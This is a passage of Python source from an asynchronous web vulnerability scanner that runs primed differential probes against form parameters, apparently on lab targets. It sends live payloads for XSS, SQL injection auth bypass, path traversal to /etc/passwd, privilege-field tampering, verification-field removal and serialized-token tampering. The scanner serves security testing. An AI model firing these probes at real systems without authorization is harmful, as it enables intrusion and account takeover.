            limit = 6 if t.get("catalog") else 3
            if per_endpoint.get(key, 0) >= limit:
                continue
            per_endpoint[key] = per_endpoint.get(key, 0) + 1
            capped.append(t)
        combined = capped
        # Seeded mode collects wider; the capped candidate filter in
        # scan() enforces the same 100-target testing cap on new work.
        # Catalog assignment targets get cheap primed differentials
        # (budget-capped in the phase), so a wider cap there does
        # not re-create the generic-matrix request blowup.
        cap = 1000 if getattr(self, "_perf_cache", None) else \
            self._target_cap(combined)
        return combined[:cap]

    async def _run_tests(self, targets: List[Dict]) -> None:
        """Run all vulnerability tests against collected targets."""
        # Sibling-target registry: form-level differentials (auth
        # bypass) are owned by one field's target; siblings must
        # know whether that owner exists in this run or they either
        # duplicate it or sacrifice their own param probes to it.
        self._sqli_target_params = {
            (str(t.get("method", "GET")).upper(),
             str(t.get("base_url", "")).rstrip("/"),
             str(t.get("param", "")))
            for t in targets
        }
        timeout = aiohttp.ClientTimeout(total=min(self._settings.timeout, 10))
        # Lab-origin targets are *.localhost hostnames; pin to loopback.
        connector = lab_connector()
        headers = self._build_headers()

        proxy = self._get_proxy()

        # DummyCookieJar: auth rides in headers. A real jar adopts the
        # fresh anonymous session cookie that login/register probes
        # set, silently logging every later authenticated probe out.
        async with aiohttp.ClientSession(trust_env=True, 
            cookie_jar=aiohttp.DummyCookieJar(),
            trace_configs=aiohttp_trace_configs(),
            timeout=timeout,
            connector=connector,
            headers=headers,
            max_line_size=131072,
            max_field_size=131072,
        ) as session:
            delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
            # Conservative cap for remote targets; loopback labs with
            # no operator delay/proxy probe wider (see perf_cache).
            from ..perf_cache import active_probe_concurrency
            sem = asyncio.Semaphore(active_probe_concurrency(
                self._settings,
                getattr(self._settings, "url", "") or "", default=5))

            async def _run_target(i: int, target: Dict,
                                  gated_only: bool = False,
                                  baseline_cache: Optional[Dict] = None
                                  ) -> None:
                if i % 10 == 0:
                    self._log(f"  Testing {i+1}/{len(targets)}: {target['param']}@{target['base_url'][:50]}")
                if baseline_cache is None:
                    baseline_cache = {}
                async with sem:
                    async def _fam(name, coro):
                        tok = _FAMILY_CTX.set(name)
                        try:
                            await coro
                        finally:
                            _FAMILY_CTX.reset(tok)
                    if target.get("content_type") == "xml":
                        await _fam("xxe", self._test_xxe(
                            session, None, target, proxy))
                        return
                    # Dead-method gate: a benign baseline answering
                    # 405/410 proves this method+path has no handler,
                    # so no family payload can reflect, error, or
                    # diverge there (value-independent, unlike 404
                    # which a different id could satisfy). The
                    # baseline is cache-shared with the families, so
                    # live targets pay nothing extra; dead ones cost
                    # two requests instead of the full matrix.
                    try:
                        _base_status, _, _, _ = await self._get_baseline(
                            session, target, proxy,
                            baseline_cache=baseline_cache)
                    except Exception:
                        _base_status = 0
                    if _base_status in (405, 410):
                        # The cached baseline follows redirects; a
                        # 405 landing page must not mask a live
                        # redirector. Confirm unredirected (dead
                        # targets pay one extra request, still far
                        # below the full matrix).
                        try:
                            _confirm, _, _, _ = \
                                await self._dispatch_target_probe(
                                    session, target,
                                    target.get("original", ""),
                                    proxy, allow_redirects=False)
                        except Exception:
                            _confirm = 0
                        if _confirm in (405, 410):
                            target["_dead_method_status"] = _confirm
                            return
                    if not gated_only:
                        await _fam("xss", self._test_xss(
                            session, None, target, proxy))
                        await _fam("sqli", self._test_sqli(
                            session, None, target, proxy,
                            baseline_cache=baseline_cache))
                    # Param-name-gated families stay: an assignment
                    # oracle verdict on SQLi/XSS says nothing about a
                    # url/file/redirect-shaped parameter.
                    await _fam("lfi", self._test_lfi(
                        session, None, target, proxy,
                        baseline_cache=baseline_cache))
                    await _fam("ssrf", self._test_ssrf(
                        session, None, target, proxy,
                        baseline_cache=baseline_cache))
                    await _fam("redirect", self._test_redirect(
                        session, None, target, proxy))
                    if not gated_only:
                        await _fam("ssti", self._test_ssti(
                            session, None, target, proxy,
                            baseline_cache=baseline_cache))
                    if not gated_only or any(
                            h in target["param"].lower() for h in
                            ("url", "redirect", "next", "return", "header")):
                        await _fam("crlf", self._test_crlf(
                            session, None, target, proxy,
                            baseline_cache=baseline_cache))
                    if not gated_only:
                        await _fam("cmdi", self._test_command_injection(
                            session, None, target, proxy,
                            baseline_cache=baseline_cache))

            # Catalog/assignment forms are stateful: the endpoint may
            # only work after its content page was opened in-session,
            # and concurrent probing of other pages clobbers that
            # state. Drive them grouped by page, one group at a time,
            # with cheap primed differential proof probes first.
            catalog = [t for t in targets
                       if t.get("catalog") and t.get("page_url")]
            catalog_ids = {id(t) for t in catalog}
            rest = [t for t in targets if id(t) not in catalog_ids]
            oracle_targets: List[Dict] = []
            _t0 = time.time()
            # Run even with zero catalog targets when catalog
            # entries/forms exist: orphan group probes prime those
            # pages live (Wave42 XXE recovery).
            if (catalog or self._has_catalog_surface()) and getattr(
                    self._settings, "authorized", False):
                oracle_targets = await self._assignment_proof_phase(
                    session, catalog, proxy)
            self._log(f"Vuln phases: assignment "
                      f"{time.time() - _t0:.1f}s/"
                      f"{getattr(self, '_requests_sent', 0)} req, "
                      f"oracle={len(oracle_targets)}/"
                      f"catalog={len(catalog)} rest={len(rest)}")
            _t0 = time.time()
            _r0 = getattr(self, "_requests_sent", 0)
            _fam0 = dict(getattr(self, "_family_requests", {}) or {})
            oracle_ids = {id(t) for t in oracle_targets}
            catalog_rest = [t for t in catalog if id(t) not in oracle_ids]
            # Dead-endpoint gate: assignment probes (benign, XSS
            # canary, SQLi true-condition) all answered 404/405/410
            # -- the endpoint does not exist for this method, so no
            # generic family payload can reflect, error, or diverge
            # there. Skip the matrix (and its prime) entirely.
            def _dead(t: Dict) -> bool:
                statuses = t.get("_assign_statuses") or []
                return len(statuses) >= 2 and all(
                    s in (404, 405, 410) for s in statuses)
            dead = [t for t in catalog_rest if _dead(t)]
            if dead:
                catalog_rest = [t for t in catalog_rest
                                if not _dead(t)]
                self._log(f"Vuln phases: dead-endpoint gate skipped "
                          f"{len(dead)} catalog targets "
                          f"(assignment probes all 404/405/410)")
            # Assignment-oracle targets already got SQLi/XSS/IDOR/auth
            # differentials; only param-gated families remain, still
            # primed per page group.
            for group in self._page_groups(oracle_targets):
                gated = [t for t in group
                         if not t.get("path_template")
                         and not t.get("_assign_proven")]
                if not gated:
                    continue
                await self._prime_page(session, group[0], proxy)
                _bcache: Dict = {}
                await asyncio.gather(
                    *(_run_target(i, t, gated_only=True,
                                  baseline_cache=_bcache)
                      for i, t in enumerate(gated)),
                    return_exceptions=True)
            for group in self._page_groups(catalog_rest):
                await self._prime_page(session, group[0], proxy)
                _bcache = {}
                if delay > 0:
                    for i, t in enumerate(group):
                        await _run_target(i, t, baseline_cache=_bcache)
                else:
                    await asyncio.gather(
                        *(_run_target(i, t, baseline_cache=_bcache)
                          for i, t in enumerate(group)),
                        return_exceptions=True)
            self._log(f"Vuln phases: catalog generic "
                      f"{time.time() - _t0:.1f}s/"
                      f"{getattr(self, '_requests_sent', 0) - _r0} req "
                      f"families={_family_delta(self, _fam0)} "
                      f"catalog_rest={len(catalog_rest)}")
            _t0 = time.time()
            _r0 = getattr(self, "_requests_sent", 0)
            _fam0 = dict(getattr(self, "_family_requests", {}) or {})
            _bcache = {}
            if delay > 0 or len(rest) <= 1:
                for i, target in enumerate(rest):
                    await _run_target(i, target, baseline_cache=_bcache)
            else:
                await asyncio.gather(
                    *(_run_target(i, target, baseline_cache=_bcache)
                      for i, target in enumerate(rest)),
                    return_exceptions=True,
                )
            self._log(f"Vuln phases: non-catalog generic "
                      f"{time.time() - _t0:.1f}s/"
                      f"{getattr(self, '_requests_sent', 0) - _r0} req "
                      f"families={_family_delta(self, _fam0)}")

    # ------------------------------------------------------------------
    # Assignment-form proof phase (catalog forms, authorized only)
    # ------------------------------------------------------------------

    def _has_catalog_surface(self) -> bool:
        """Catalog entries/forms in recon, even if every form was
        fieldless or its content fetch failed (no targets built)."""
        if not self._recon:
            return False
        return any(
            isinstance(getattr(f, "metadata", None), dict)
            and (f.metadata.get("catalog_entry")
                 or f.metadata.get("catalog_form"))
            for sr in getattr(self._recon, "scan_results", []) or []
            for f in getattr(sr, "findings", []) or [])

    @staticmethod
    def _page_groups(targets: List[Dict]) -> List[List[Dict]]:
        groups: Dict[str, List[Dict]] = {}
        for t in targets:
            groups.setdefault(t.get("page_url") or "", []).append(t)
        return list(groups.values())

    async def _prime_page(self, session, target, proxy) -> None:
        """Open the form's content page in-session before submitting.

        Stateful assignment/wizard endpoints key off server-side
        session context set by viewing the page; submitting cold
        500s or silently no-ops and every payload family misses.
        """
        await self._prime_page_body(session, target, proxy)

    async def _prime_page_body(self, session, target, proxy) -> str:
        """Prime the content page and return its body (form/issuer
        harvesting for the JWT group probe rides on the same fetch)."""
        page_url = target.get("page_url") or ""
        if not page_url:
            return ""
        # One transient 5xx/empty/timeout must not leave the group
        # unprimed (Wave42: group probes gate on this body, so a
        # single failed prime silently skipped the XXE pair).
        for attempt in range(2):
            try:
                self._requests_sent = getattr(
                    self, "_requests_sent", 0) + 1
                async with session.get(page_url, proxy=proxy,
                                       allow_redirects=True) as resp:
                    body = await resp.text(errors="ignore")
                    if resp.status < 500 and body.strip():
                        return body
                    if attempt == 1:
                        return body
            except (aiohttp.ClientError, asyncio.TimeoutError):
                if attempt == 1:
                    return ""
        return ""

    def _emit_assignment(self, target, *, title, severity, vuln_type,
                         payload, status, body, quote, delta, controls,
                         cwe, remediation,
                         owasp="A03:2021 Injection"):
        from ..assignment_proof import build_proof

        proof = build_proof(
            method=target.get("method", "GET"), url=target["base_url"],
            page_url=target.get("page_url", ""), payload=payload,
            status=status, body=body, evidence_quote=quote,
            delta=delta, controls=controls)
        self._add_finding(Finding(
            severity=severity, category="vulns", title=title,
            description=(f"{vuln_type} proven on assignment form "
                         f"parameter '{target['param']}' by primed "
                         f"differential probes with benign/false "
                         f"controls."),
            evidence=(f"Payload: {payload}\nPrimed page: "
                      f"{target.get('page_url', '')}\n"
                      f"Evidence: {quote[:200]}\nDelta: {delta}"),
            # Candidate only: the validation engine elevates to
            # VERIFIED after the receipt gate checks this proof.
            url=target["base_url"][:2000], confidence="LIKELY",
            remediation=remediation,
            metadata={
                "vuln_type": vuln_type,
                "parameter": target["param"],
                "payload": payload,
                "original": target.get("original", ""),
                "method": target.get("method", "GET"),
                "content_type": target.get("content_type", "query"),
                "all_params": dict(target.get("all_params") or {}),
                "page_url": target.get("page_url", ""),
                "assignment_proof": True,
                "proof": proof,
                "proof_attached": True,
                "cwe": cwe,
                "owasp": owasp,
            }))

    async def _assignment_proof_phase(self, session, catalog,
                                      proxy) -> List[Dict]:
        """Cheap primed differentials per catalog target.

        Returns targets whose endpoint answered with a structured
        assignment oracle (success boolean): those skip the generic
        ungated family matrix, which is where the request budget
        used to burn (~40 req/target, mostly against 500s).
        """
        oracle: List[Dict] = []
        # Fair-share: ~4.5 req/target measured live; a flat 700
        # starved late page groups (group probes skipped).
        budget = max(800, 6 * len(catalog) + 100)
        groups = self._page_groups(catalog)
        # Orphan catalog pages: every form fieldless (live XXE
        # lesson), so no catalog target carries the page and group
        # probes would never run there. Synthesize a group-only
        # pseudo-target per such page from catalog_form findings.
        grouped_pages = {g[0].get("page_url") for g in groups}
        grouped_paths = {urlparse(p).path for p in grouped_pages if p}
        orphan_pages = []
        if self._recon and hasattr(self._recon, "scan_results"):
            for sr in self._recon.scan_results:
                for f in sr.findings:
                    meta = f.metadata if isinstance(
                        getattr(f, "metadata", None), dict) else {}
                    # Wave42: catalog_entry pages whose content
                    # fetch failed carry no forms, but priming
                    # re-fetches the page live and group probes
                    # parse its forms there -- synthesize orphans
                    # for them too, not just fieldless-form pages.
                    if meta.get("catalog_entry"):
                        page = str(getattr(f, "url", "") or "")
                    elif meta.get("catalog_form"):
                        page = str(meta.get("page_url") or "")
                    else:
                        continue
                    if page.startswith("http") \
                            and page not in grouped_pages \
                            and urlparse(page).path not in grouped_paths \
                            and page not in orphan_pages:
                        orphan_pages.append(page)
        for page in orphan_pages[:32]:
            groups.append([{"page_url": page, "base_url": page,
                            "param": "", "_orphan": True}])
        self._log(f"Assignment proof: {len(catalog)} catalog targets "
                  f"in {len(groups)} page groups "
                  f"({len(orphan_pages[:32])} orphan)")
        # Two lanes when a second disposable identity exists: page
        # context is per-session state, so groups sharing a session
        # must stay sequential, but distinct sessions can interleave.
        cookie_b = (getattr(self._settings, "identity_b_cookie", "")
                    or "").strip()
        cookie_a = (getattr(self._settings, "identity_a_cookie", "")
                    or getattr(self._settings, "auth_cookie", "")
                    or "").strip()
        # Wave 44 identity affinity (see assignment_lane_groups):
        # path-template groups ride the identity the counterfactual
        # experiment calibrated as -- primary, or the handed-off
        # CF-manufactured owner when that is a distinct identity.
        cf_headers = getattr(self._settings,
                             "_counterfactual_owner_headers", None) \
            or {}
        cf_cookie = str(cf_headers.get("Cookie") or "").strip()
        cf_lane = bool(cf_cookie and cf_cookie not in
                       (cookie_a, cookie_b))
        two_lanes = bool(cookie_b and cookie_b != cookie_a
                         and len(groups) > 1)
        grouped = assignment_lane_groups(
            groups, two_lanes=two_lanes, cf_lane=cf_lane)
        # Lanes carry (session, groups, own_cookie, other_cookie):
        # the other manufactured identity is the IDOR canary source.
        lanes = [(session, grouped["primary"], cookie_a, cookie_b)]
        extra_sessions = []

        def _lane_session(cookie):
            headers = self._build_headers()
            headers["Cookie"] = cookie
            sess = aiohttp.ClientSession(trust_env=True, 
                cookie_jar=aiohttp.DummyCookieJar(),
                trace_configs=aiohttp_trace_configs(),
                timeout=aiohttp.ClientTimeout(
                    total=min(self._settings.timeout, 10)),
                connector=lab_connector(), headers=headers,
                max_line_size=131072, max_field_size=131072)
            extra_sessions.append(sess)
            return sess

        if grouped["secondary"]:
            lanes.append((_lane_session(cookie_b),
                          grouped["secondary"], cookie_b, cookie_a))
        if grouped["counterfactual"]:
            lanes.append((_lane_session(cf_cookie),
                          grouped["counterfactual"], cf_cookie,
                          cookie_b or cookie_a))

        # Cross-identity canary precompute, before lanes start: the
        # other manufactured identity's own record id per path
        # template. Doing this mid-lane would clobber the other
        # lane's per-session page context.
        self._idor_canary = {}
        if cookie_b and cookie_b != cookie_a:
            from ..assignment_proof import identity_fields
            headers = self._build_headers()
            headers["Cookie"] = cookie_b
            async with aiohttp.ClientSession(trust_env=True, 
                    cookie_jar=aiohttp.DummyCookieJar(),
                    trace_configs=aiohttp_trace_configs(),
                    timeout=aiohttp.ClientTimeout(
                        total=min(self._settings.timeout, 10)),
                    connector=lab_connector(), headers=headers,
                    max_line_size=131072,
                    max_field_size=131072) as canary_sess:
                templates = [t for t in catalog
                             if t.get("path_template")][:8]
                for t in templates:
                    await self._prime_page(canary_sess, t, proxy)
                    sibling = re.sub(r"/\{[^}/]+\}", "",
                                     t["base_url"])
                    try:
                        self._requests_sent = getattr(
                            self, "_requests_sent", 0) + 1
                        async with canary_sess.get(
                                sibling, proxy=proxy,
                                allow_redirects=True) as resp:
                            body = await resp.text(errors="ignore")
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        continue
                    fields = identity_fields(body)
                    cid = next((str(fields[k]) for k in
                                ("userid", "user_id", "id",
                                 "accountid", "account_id")
                                if k in fields), "")
                    if cid:
                        self._idor_canary[t["base_url"]] = {
                            "id": cid, "name": fields.get("name", "")}

        async def _lane(sess, lane_groups, own_cookie, other_cookie):
            for group in lane_groups:
                page_body = await self._prime_page_body(
                    sess, group[0], proxy)
                # JWT group probes are pricier than per-target
                # differentials; keep phase-budget headroom for them.
                if getattr(self, "_requests_sent", 0) < budget - 100:
                    try:
                        await self._assignment_jwt_group(
                            sess, group, proxy, page_body,
                            own_cookie=own_cookie)
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        pass
                    # XXE content-type switch + hidden-admin-link
                    # probes ride on the same primed page body.
                    try:
                        await self._assignment_xxe_group(
                            sess, group, proxy, page_body)
                        await self._assignment_admin_group(
                            sess, group, proxy, page_body,
                            own_cookie=own_cookie)
                        await self._assignment_csrf_flag_group(
                            sess, group, proxy, page_body)
                        await self._assignment_hidden_menu_group(
                            sess, group, proxy, page_body)
                        await self._assignment_upload_group(
                            sess, group, proxy, page_body)
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        pass
                    # Group probes may move page context;
                    # re-prime before the per-target differentials.
                    await self._prime_page(sess, group[0], proxy)
                if group[0].get("_orphan"):
                    continue
                for target in group:
                    if getattr(self, "_requests_sent", 0) >= budget:
                        return
                    try:
                        if await self._assignment_probe(
                                sess, target, proxy, group=group,
                                other_cookie=other_cookie,
                                page_body=page_body):
                            oracle.append(target)
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        continue

        try:
            await asyncio.gather(
                *(_lane(sess, gs, own, other)
                  for sess, gs, own, other in lanes),
                return_exceptions=True)
        finally:
            for extra in extra_sessions:
                await extra.close()
        self._log(f"Assignment proof: {len(oracle)} oracle targets, "
                  f"{len(catalog) - len(oracle)} fall through to "
                  f"generic families")
        return oracle

    async def _assignment_probe(self, session, target, proxy,
                                group=None, other_cookie="",
                                page_body="") -> bool:
        from ..assignment_proof import identity_fields, is_id_param, \
            success_state
        from ..injection_probes import pick_auth_fields

        param = target["param"]
        path = urlparse(target["base_url"]).path
        if target.get("path_template"):
            return await self._assignment_idor(
                session, target, proxy, group=group,
                other_cookie=other_cookie)

        auth_fields = pick_auth_fields(
            param, target.get("all_params") or {}, path)
        if auth_fields and param != auth_fields[0]:
            # Password sibling: the identity target drives the form.
            return True
        probe = dict(target)
        overrides: Dict[str, str] = {}
        if auth_fields:
            probe["param"] = auth_fields[0]
            if auth_fields[1]:
                overrides[auth_fields[1]] = "WrWrong1234"

        async def send(value, extra_overrides=None, headers=None):
            merged = dict(overrides)
            if extra_overrides:
                merged.update(extra_overrides)
            result = await self._dispatch_target_probe(
                session, probe, value, proxy, allow_redirects=True,
                overrides=merged or None, headers=headers)
            # Assignment-phase responsiveness, for generic-phase
            # economy gating (dead endpoints need no family matrix).
            target.setdefault("_assign_statuses", []).append(result[0])
            return result

        original = str(target.get("original") or "")
        benign = original or ("1" if is_id_param(param) else "wrcontrol123")
        if auth_fields:
            benign = "wr_no_such_user_1234"
        b_status, _h, b_body, _u = await send(benign)
        oracle = success_state(b_body) is not None
        controls = {"benign_status": b_status,
                    "benign_success": success_state(b_body)}
        proven = False

        # Remaining lesson classes, gated by generic form shape
        # (url/file/verification/privilege/serialized/state-change).
        # A gated proof returns early: the form's class is proven
        # and the XSS/SQLi differentials would only burn budget.
        if not auth_fields and await self._assignment_gated_classes(
                session, target, proxy, send, benign, b_body,
                controls, page_body=page_body):
            target["_assign_proven"] = True
            return True

        # Price/total tampering: a client-supplied total the server
        # trusts. Baseline carries the form's own total; a tiny
        # total flipping the assignment oracle is proof.
        if re.search(r"total|price|amount|cost|sum", param, re.I) \
                and success_state(b_body) is False:
            for tiny in ("0.01", "0", "-1"):
                status, _h, body, _u = await send(tiny)
                oracle = oracle or success_state(body) is not None
                if success_state(body) is True:
                    quote = next(
                        (ln.strip()[:160] for ln in body.splitlines()
                         if "true" in ln.lower()), body[:160])
                    self._emit_assignment(
                        target,
                        title=f"Price Tampering: {param} @ {path}",
                        severity=Severity.HIGH,
                        vuln_type="Business Logic (assignment price "
                                  "tampering)",
                        payload=tiny, status=status, body=body,
                        quote=quote,
                        delta=(f"Form total {benign!r} success=False; "
                               f"tampered total {tiny!r} "
                               f"success=True"),
                        controls=controls, cwe="CWE-472",
                        remediation="Compute totals server-side from "
                                    "catalog prices; never trust a "
                                    "client-supplied total.")
                    proven = True
                    break

        # XSS: unencoded reflection + success flip (or executable
        # HTML context when there is no assignment oracle).
        if not auth_fields:
            canary = f"wrx{secrets.token_hex(4)}"
            payload = f"<script>alert({canary})</script>"
            status, headers, body, _u = await send(payload)
            oracle = oracle or success_state(body) is not None
            reflected = payload in body or \
                f"alert({canary})" in body and "<script>" in body
            flip = success_state(b_body) is False and \
                success_state(body) is True
            ct = headers.get("content-type", "").lower()
            executable = False
            if "html" in ct and canary in body:
                from ..validation.xss import \
                    _find_executable_xss_context
                executable = bool(_find_executable_xss_context(
                    body, canary, payload, expect_context="script"))
            if reflected and canary not in b_body and (flip or executable):
                quote = payload if payload in body else canary
                self._emit_assignment(
                    target, title=f"XSS: {param} @ {path}",
                    severity=Severity.HIGH,
                    vuln_type="Reflected XSS (assignment proof)",
                    payload=payload, status=status, body=body,
                    quote=quote,
                    delta=("Benign control success=False; script "
                           "payload reflected unencoded and "
                           "success=True" if flip else
                           "Script payload reflected unencoded in "
                           "executable HTML context; benign control "
                           "carried no canary"),
                    controls=controls, cwe="CWE-79",
                    remediation="Encode output for the HTML context; "
                                "never reflect input as markup.")
                proven = True

        # SQLi boolean/auth differential: true condition flips the
        # assignment oracle, false twin does not.
        true_payload = "' OR '1'='1"
        false_payload = "' OR '1'='2"
        if auth_fields:
            true_payload, false_payload = "' OR '1'='1'--", "' OR '1'='2'--"
        t_status, _h, t_body, _u = await send(true_payload)
        oracle = oracle or success_state(t_body) is not None
        # Generic-phase economy: byte-identical benign vs
        # true-condition responses mean the parameter is
        # parameterized/ignored -- generic boolean-blind pairs
        # cannot diverge there (error-based probes still run).
        import hashlib as _hashlib
        target["_assign_benign_hash"] = _hashlib.sha256(
            _norm_body(b_body, benign).encode(
                "utf-8", "ignore")).hexdigest()
        target["_assign_true_hash"] = _hashlib.sha256(
            _norm_body(t_body, true_payload).encode(
                "utf-8", "ignore")).hexdigest()
        if success_state(b_body) is False and \
                success_state(t_body) is True:
            f_status, _h, f_body, _u = await send(false_payload)
            if success_state(f_body) is not True:
                quote = next(
                    (ln.strip()[:160] for ln in t_body.splitlines()
                     if "true" in ln.lower()), t_body[:160])
                self._emit_assignment(
                    target,
                    title=(f"SQLi: {probe['param']} @ {path}"),
                    severity=Severity.CRITICAL,
                    vuln_type=("SQL Injection (assignment auth-bypass "
                               "differential)" if auth_fields else
                               "SQL Injection (assignment boolean "
                               "differential)"),
                    payload=true_payload, status=t_status, body=t_body,
                    quote=quote,
                    delta=("Benign success=False, true-condition "
                           "success=True, false-condition "
                           f"success={success_state(f_body)}"),
                    controls={**controls,
                              "false_status": f_status,
                              "false_success": success_state(f_body)},
                    cwe="CWE-89",
                    remediation="Use parameterized queries for all "
                                "database access.")
                proven = True

        # SQLi error oracle: quote breaker errors, escaped control
        # and benign do not. A parameter that exists to accept SQL
        # text (query/statement) errors on malformed SQL by design;
        # that is not injection, so error-only proof is skipped
        # there (a success flip above still counts).
        if not proven and param.lower() not in (
                "query", "sql", "statement", "sqlquery", "sql_query"):
            q_status, _h, q_body, _u = await send("'")
            oracle = oracle or success_state(q_body) is not None
            match = _SQLI_ERROR_PATTERNS.search(q_body)
            if match and not _SQLI_ERROR_PATTERNS.search(b_body):
                c_status, _h, c_body, _u = await send("''")
                if not _SQLI_ERROR_PATTERNS.search(c_body):
                    self._emit_assignment(
                        target, title=f"SQLi: {param} @ {path}",
                        severity=Severity.CRITICAL,
                        vuln_type="SQL Injection (assignment error "
                                  "differential)",
                        payload="'", status=q_status, body=q_body,
                        quote=match.group(0)[:200],
                        delta=("Quote breaker produced SQL error "
                               f"{match.group(0)[:80]!r}; benign and "
                               "escaped-quote controls clean"),
                        controls={**controls,
                                  "escaped_status": c_status},
                        cwe="CWE-89",
                        remediation="Use parameterized queries for "
                                    "all database access.")
                    proven = True
        return oracle

    def _assign_dedupe(self, key: str) -> bool:
        """True when this class+form was already proven (skip)."""
        emitted = getattr(self, "_assign_emitted", None)
        if emitted is None:
            emitted = self._assign_emitted = set()
        if key in emitted:
            return True
        emitted.add(key)
        return False

    async def _assignment_gated_classes(self, session, target, proxy,
                                        send, benign, b_body,
                                        controls, page_body="") -> bool:
        """SSRF / traversal / auth-bypass / privilege / deserialization
        / CSRF differentials, gated by generic form shape.

        Flip-based classes require the benign control to be silent
        (success=False) and a class-specific negative control to
        stay silent; traversal requires emerged file signature.
        Returns True when a class was proven for this form.
        """
        from ..assignment_proof import (build_java_serialized,
                                       delay_seconds,
                                       field_name_mangles,
                                       is_file_param,
                                       is_url_param, java_uid_candidates,
                                       parse_java_serializable,
                                       privilege_fields,
                                       ssrf_loopback_payloads,
                                       ssrf_page_urls,
                                       ssrf_sibling_candidates,
                                       success_quote, success_state,
                                       tamper_serialized,
                                       traversal_payloads,
                                       verification_fields)

        param = target["param"]
        path = urlparse(target["base_url"]).path
        all_params = dict(target.get("all_params") or {})
        original = str(target.get("original") or "")
        benign_silent = success_state(b_body) is False
        base_controls = dict(controls)

        def already(cls):
            key = f"{cls}:{target['base_url']}"
            emitted = getattr(self, "_assign_emitted", set())
            return key in emitted

        # --- Path traversal: file-shaped parameter, signature proof.
        if is_file_param(param, original) \
                and "root:x:0:0:" not in b_body:
            if already("traversal"):
                return True
            c_status, _h, c_body, _u = await send(
                "../../../../etc/wr-nonexistent123")
            if "root:x:0:0:" not in c_body:
                for payload in traversal_payloads():
                    status, _h, body, _u = await send(payload)
                    if "root:x:0:0:" in body:
                        if self._assign_dedupe(
                                f"traversal:{target['base_url']}"):
                            return True
                        self._emit_assignment(
                            target,
                            title=f"Path Traversal: {param} @ {path}",
                            severity=Severity.CRITICAL,
                            vuln_type="Path Traversal (assignment "
                                      "file-read proof)",
                            payload=payload, status=status, body=body,
                            quote="root:x:0:0:",
                            delta=("Traversal payload returned passwd "
                                   "signature; benign and nonexistent-"
                                   "file controls carried none"),
                            controls={**base_controls,
                                      "nonexistent_status": c_status},
                            cwe="CWE-22",
                            remediation="Resolve user-supplied paths "
                                        "against an allowlisted base "
                                        "directory; reject traversal.",
                            owasp="A01:2021 Broken Access Control")
                        return True

        if not benign_silent:
            return False

        # --- Privilege-field tampering (role/isAdmin/... sibling).
        priv = privilege_fields(all_params)
        if priv:
            if already("privilege"):
                return True
            field = priv[0]
            current = str(all_params.get(field) or "")
            if current.lower() not in ("admin", "true", "1",
                                       "role_admin"):
                value = original if param != field else current
                g_status, _h, g_body, _u = await send(
                    value, extra_overrides={field: "wrgarbage123"})
                if success_state(g_body) is not True:
                    for attempt in ("admin", "true", "1"):
                        status, _h, body, _u = await send(
                            value, extra_overrides={field: attempt})
                        if success_state(body) is True:
                            if self._assign_dedupe(
                                    f"privilege:{target['base_url']}"):
                                return True
                            self._emit_assignment(
                                target,
                                title=f"Privilege Tampering: {field} "
                                      f"@ {path}",
                                severity=Severity.HIGH,
                                vuln_type="Privilege Escalation "
                                          "(assignment field-tamper "
                                          "proof)",
                                payload=f"{field}={attempt}",
                                status=status, body=body,
                                quote=success_quote(body),
                                delta=(f"Form {field}={current!r} and "
                                       f"garbage control silent; "
                                       f"{field}={attempt!r} "
                                       f"success=True"),
                                controls={**base_controls,
                                          "garbage_status": g_status,
                                          "garbage_success":
                                              success_state(g_body)},
                                cwe="CWE-862",
                                remediation="Derive role/privilege "
                                            "server-side from the "
                                            "session; ignore client-"
                                            "supplied privilege fields.",
                                owasp="A01:2021 Broken Access Control")
                            return True

        # --- Auth bypass: verification-field removal / renaming.
        # Omission may be checked while a renamed field slips an
        # exact-name parameter-map lookup entirely.
        verify = verification_fields(all_params)
        if verify and len(all_params) > len(verify):
            if already("authbypass"):
                return True
            value = original or benign
            wrong = {f: "wrwrong123" for f in verify}
            w_status, _h, w_body, _u = await send(
                "wrwrong123" if param in verify else value,
                extra_overrides=wrong)
            if success_state(w_body) is not True:
                attempts = [
                    ("omitted", {f: None for f in verify}),
                    ("emptied", {f: "" for f in verify}),
                ]
                if len(verify) > 1:
                    attempts.append(
                        ("one-omitted", {verify[0]: None}))
                attempts.extend(field_name_mangles(verify))
                for label, extra in attempts:
                    status, _h, body, _u = await send(
                        value, extra_overrides=extra)
                    if success_state(body) is True:
                        if self._assign_dedupe(
                                f"authbypass:{target['base_url']}"):
                            return True
                        self._emit_assignment(
                            target,
                            title=f"Auth Bypass: {','.join(verify)} "
                                  f"@ {path}",
                            severity=Severity.CRITICAL,
                            vuln_type="Authentication Bypass "
                                      "(assignment verification-"
                                      "removal/rename proof)",
                            payload=f"<{label}: {','.join(verify)}>",
                            status=status, body=body,
                            quote=success_quote(body),
                            delta=(f"Wrong verification answers "
                                   f"silent; verification fields "
                                   f"{label} success=True"),
                            controls={**base_controls,
                                      "wrong_status": w_status,
                                      "wrong_success":
                                          success_state(w_body)},
                            cwe="CWE-287",
                            remediation="Require and verify every "
                                        "verification field server-"
                                        "side; missing fields must "
                                        "fail closed.",
                            owasp="A07:2021 Identification and "
                                  "Authentication Failures")
                        return True

        # --- Deserialization: serialized-token value tamper.
        tampered = tamper_serialized(original)
        if tampered:
            if already("deserialization"):
                return True
            g_status, _h, g_body, _u = await send("wrgarbage123")
            if success_state(g_body) is not True:
                status, _h, body, _u = await send(tampered)
                if success_state(body) is True:
                    if self._assign_dedupe(
                            f"deserialization:{target['base_url']}"):
                        return True
                    self._emit_assignment(
                        target,
                        title=f"Deserialization: {param} @ {path}",
                        severity=Severity.CRITICAL,
                        vuln_type="Insecure Deserialization "
                                  "(assignment token-tamper proof)",
                        payload="<serialized token, same-length "
                                "value tamper>",
                        status=status, body=body,
                        quote=success_quote(body),
                        delta=("Original token and garbage control "
                               "silent; same-length value-tampered "
                               "serialized token success=True"),
                        controls={**base_controls,
                                  "garbage_status": g_status,
                                  "garbage_success":
                                      success_state(g_body)},
                        cwe="CWE-502",
                        remediation="Never deserialize untrusted "
                                    "input; use signed, typed data "
                                    "formats instead.",
                        owasp="A08:2021 Software and Data "
                              "Integrity Failures")
                    return True

        # --- Deserialization: gadget class printed in the page.
        # The form token is often empty and the page token a plain
        # harmless String; the printed Serializable contract lets
        # the scanner construct the object generically. Proof is a
        # harmless sleep differential (action field) and/or oracle
        # flip, with garbage + echo controls staying fast/silent.
